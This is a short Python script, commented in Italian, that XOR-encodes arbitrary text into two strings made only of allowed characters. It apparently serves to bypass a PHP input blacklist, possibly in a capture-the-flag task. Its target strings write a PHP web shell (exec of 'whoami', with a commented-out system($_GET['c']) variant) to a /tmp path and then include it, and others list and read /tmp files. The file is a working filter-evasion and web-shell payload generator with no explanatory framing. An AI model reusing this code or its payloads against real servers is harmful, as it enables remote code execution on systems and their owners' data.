def generate_xor_strings(target):
    # Caratteri printable consentiti
    allowed = set('@ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789')
    
    # Caratteri da escludere esplicitamente
    forbidden = {'"', '.', '*', '[', '\\', '=', '`'}
    allowed_chars = allowed - forbidden
    
    mask = ""
    result = ""
    
    for char in target:
        found = False
        # Range 'A' (65) through 'z' (122)
        for m in range(65, 123):
            xor_char = chr(m ^ ord(char))
            # Verifichiamo che entrambi i caratteri (mask e risultato XOR) siano consentiti
            if chr(m) in allowed_chars and xor_char in allowed_chars:
                mask += chr(m)
                result += xor_char
                found = True
                break
        
        if not found:
            raise ValueError(f"Impossibile codificare il carattere: {repr(char)} - prova ad ampliare i caratteri consentiti")
    
    return mask, result

# target = r"""echo "<?php system(\$_GET['c']); ?>" > /tmp/tmp.PR3Ra6ao2g"""
target = """echo '<?php echo exec("whoami"); ?>' > /tmp/tmp.PR3Ra6ao2g/shell.php """
# target = """cat /tmp/tmp.PR3Ra6ao2g/shell.php"""
# target = "system"
# target = "ls -la /tmp/*"
target = """include '/tmp/tmp.PR3Ra6ao2g/shell.php';"""
# target = "exec"

s1, s2 = generate_xor_strings(target)
print(f'("{s1}"^"{s2}")')

# Verifica
verify = ''.join(chr(ord(a) ^ ord(b)) for a, b in zip(s1, s2))
print(f"Verifica: {verify}")